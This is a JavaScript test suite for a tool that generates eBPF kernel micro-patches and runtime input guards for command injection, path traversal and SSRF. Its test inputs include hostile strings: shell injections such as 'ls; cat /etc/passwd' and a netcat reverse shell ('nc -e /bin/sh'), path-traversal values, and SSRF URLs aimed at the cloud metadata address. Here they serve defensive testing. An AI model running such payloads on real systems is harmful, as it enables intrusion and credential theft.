import test from 'node:test';
import assert from 'node:assert/strict';

import {
  KernelHookType,
  MicroPatchStatus,
  SecurityMicroPatchError,
  EbpfOpcode,
  EbpfBytecodeInstruction,
  EbpfMicroPatchSynthesizer,
  SelfAssemblingPatchManager,
  KernelPatchReceipt
} from '../src/kernel_patch/self_assembling_kernel_patch.mjs';

test('Self-Assembling Kernel Security Micro-Patches Suite', async (t) => {
  await t.test('EbpfBytecodeInstruction serializes to 8-byte buffer and disassembles accurately', () => {
    const movIns = EbpfBytecodeInstruction.movImm(0, 42);
    assert.equal(movIns.opcode, EbpfOpcode.ALU64_MOV_K);
    assert.equal(movIns.dst, 0);
    assert.equal(movIns.imm, 42);

    const buf = movIns.toBytes();
    assert.equal(buf.length, 8);
    assert.equal(buf[0], EbpfOpcode.ALU64_MOV_K);
    assert.equal(movIns.disassemble(), 'r0 = 42');

    const exitIns = EbpfBytecodeInstruction.exit();
    assert.equal(exitIns.opcode, EbpfOpcode.JMP_EXIT);
    assert.equal(exitIns.disassemble(), 'exit');
  });

  await t.test('EbpfMicroPatchSynthesizer infers correct kernel hook types from SAST CWE', () => {
    const synth = new EbpfMicroPatchSynthesizer();

    const cmdFinding = { id: 'F1', cwe: 'CWE-78', ruleId: 'command_injection' };
    assert.equal(synth.inferHookType(cmdFinding), KernelHookType.LSM_BPRM_CHECK);

    const pathFinding = { id: 'F2', cwe: 'CWE-22', ruleId: 'path_traversal' };
    assert.equal(synth.inferHookType(pathFinding), KernelHookType.LSM_FILE_OPEN);

    const ssrfFinding = { id: 'F3', cwe: 'CWE-918', ruleId: 'ssrf' };
    assert.equal(synth.inferHookType(ssrfFinding), KernelHookType.SOCKET_CONNECT);

    const otherFinding = { id: 'F4', cwe: 'CWE-1321', ruleId: 'prototype_pollution' };
    assert.equal(synth.inferHookType(otherFinding), KernelHookType.RUNTIME_V8_INTERCEPT);
  });

  await t.test('EbpfMicroPatchSynthesizer synthesizes valid bounded C eBPF source', () => {
    const synth = new EbpfMicroPatchSynthesizer();
    const finding = { id: 'FINDING-EXEC', cwe: 'CWE-78' };
    const cSource = synth.synthesizeBpfSource(finding);

    assert.ok(cSource.includes('#include <vmlinux.h>'));
    assert.ok(cSource.includes('SEC("lsm/bprm_check_security")'));
    assert.ok(cSource.includes('bpf_probe_read_user_str'));
    assert.ok(cSource.includes('MAX_ARG_LEN'));
    assert.ok(cSource.includes('-EPERM'));
  });

  await t.test('Virtual BPF Verifier approves safe bounded bytecode and rejects malformed instructions', () => {
    const synth = new EbpfMicroPatchSynthesizer();
    const finding = { id: 'FINDING-PATH', cwe: 'CWE-22' };
    const validInstructions = synth.assembleBytecode(finding);

    const result = synth.verifyBytecode(validInstructions);
    assert.equal(result.valid, true);
    assert.equal(result.errors.length, 0);
    assert.ok(result.instructionCount > 0);

    // Reject program without terminating exit
    const badProgram1 = [EbpfBytecodeInstruction.movImm(0, 1)];
    const result1 = synth.verifyBytecode(badProgram1);
    assert.equal(result1.valid, false);
    assert.ok(result1.errors.some(e => e.includes('terminate with an exit')));

    // Reject program writing to r10 (frame pointer)
    const badProgram2 = [
      EbpfBytecodeInstruction.movImm(10, 99),
      EbpfBytecodeInstruction.exit()
    ];
    const result2 = synth.verifyBytecode(badProgram2);
    assert.equal(result2.valid, false);
    assert.ok(result2.errors.some(e => e.includes('frame pointer r10')));

    // Reject program with backward jump loop
    const badProgram3 = [
      EbpfBytecodeInstruction.movImm(0, 0),
      EbpfBytecodeInstruction.ja(-2), // Negative offset loop
      EbpfBytecodeInstruction.exit()
    ];
    const result3 = synth.verifyBytecode(badProgram3);
    assert.equal(result3.valid, false);
    assert.ok(result3.errors.some(e => e.includes('Backward jump offset')));
  });

  await t.test('Runtime V8 Interceptor blocks malicious attacks while allowing clean inputs', () => {
    const synth = new EbpfMicroPatchSynthesizer();

    // CWE-78 Command Injection Interceptor
    const cmdGuard = synth.synthesizeRuntimeInterceptor({ cwe: 'CWE-78' });
    assert.equal(cmdGuard('ls -la').blocked, false);
    assert.equal(cmdGuard('echo "hello world"').blocked, false);

    assert.equal(cmdGuard('ls; cat /etc/passwd').blocked, true);
    assert.equal(cmdGuard('file.txt | rm -rf /').blocked, true);
    assert.equal(cmdGuard('ping 8.8.8.8 & curl evil.com').blocked, true);
    assert.equal(cmdGuard('`whoami`').blocked, true);
    assert.equal(cmdGuard('$(id)').blocked, true);

    // CWE-22 Path Traversal Interceptor
    const pathGuard = synth.synthesizeRuntimeInterceptor({ cwe: 'CWE-22' });
    assert.equal(pathGuard('docs/readme.txt').blocked, false);
    assert.equal(pathGuard('/var/app/static/avatar.png').blocked, false);

    assert.equal(pathGuard('../../../etc/shadow').blocked, true);
    assert.equal(pathGuard('uploads/..\\..\\windows\\system32').blocked, true);
    assert.equal(pathGuard('file.pdf\0.exe').blocked, true);

    // CWE-918 SSRF Interceptor
    const ssrfGuard = synth.synthesizeRuntimeInterceptor({ cwe: 'CWE-918' });
    assert.equal(ssrfGuard('https://api.github.com/repos').blocked, false);
    assert.equal(ssrfGuard('http://127.0.0.1:8080/admin').blocked, true);
    assert.equal(ssrfGuard('http://169.254.169.254/latest/meta-data').blocked, true);
  });

  await t.test('SelfAssemblingPatchManager manages complete lifecycle: synthesize -> verify -> activate -> test -> revert', () => {
    const manager = new SelfAssemblingPatchManager();
    const finding = {
      id: 'FINDING-CWE78-001',
      ruleId: 'command_injection',
      cwe: 'CWE-78'
    };

    // 1. Synthesize
    const patch = manager.synthesizePatch(finding);
    assert.equal(patch.status, MicroPatchStatus.SYNTHESIZED);
    assert.ok(patch.patchId.startsWith('kpatch_'));
    assert.ok(patch.bpfBytecode.length > 0);

    // 2. Verify
    const verifyRes = manager.verifyPatch(patch.patchId);
    assert.equal(verifyRes.verified, true);
    assert.equal(verifyRes.status, MicroPatchStatus.VERIFIED);

    // 3. Activate
    const receipt = manager.activatePatch(patch.patchId);
    assert.equal(receipt.status, MicroPatchStatus.ACTIVE);
    assert.equal(receipt.cwe, 'CWE-78');
    assert.equal(receipt.verify(), true);

    // 4. Test Ingress
    const cleanTest = manager.testInput(patch.patchId, 'safe-input.txt');
    assert.equal(cleanTest.blocked, false);

    const exploitTest = manager.testInput(patch.patchId, 'input.txt; nc -e /bin/sh 10.0.0.1');
    assert.equal(exploitTest.blocked, true);
    assert.ok(exploitTest.reason.includes('Command Injection'));

    // Check telemetry
    const telem = manager.getTelemetry(patch.patchId);
    assert.equal(telem.invocationCount, 2);
    assert.equal(telem.blockedCount, 1);
    assert.equal(telem.allowedCount, 1);
    assert.ok(telem.lastBlockedTimestamp !== null);

    // 5. Revert
    const revertRes = manager.revertPatch(patch.patchId);
    assert.equal(revertRes.reverted, true);
    assert.equal(revertRes.status, MicroPatchStatus.REVERTED);

    // Inputs now pass through unhindered
    const afterRevert = manager.testInput(patch.patchId, 'input.txt; evil_command');
    assert.equal(afterRevert.blocked, false);
  });

  await t.test('KernelPatchReceipt detects tampering of receipt fields', () => {
    const receipt = new KernelPatchReceipt({
      patchId: 'kpatch_12345',
      findingId: 'F-001',
      cwe: 'CWE-78',
      hookType: KernelHookType.LSM_BPRM_CHECK,
      status: MicroPatchStatus.ACTIVE,
      instructionCount: 12,
      bpfBytecodeDigest: 'abcdef0123456789',
      bpfSourceDigest: '9876543210fedcba'
    });

    assert.equal(receipt.verify(), true);

    // Tamper with hookType
    receipt.hookType = KernelHookType.LSM_FILE_OPEN;
    assert.equal(receipt.verify(), false);
  });
});
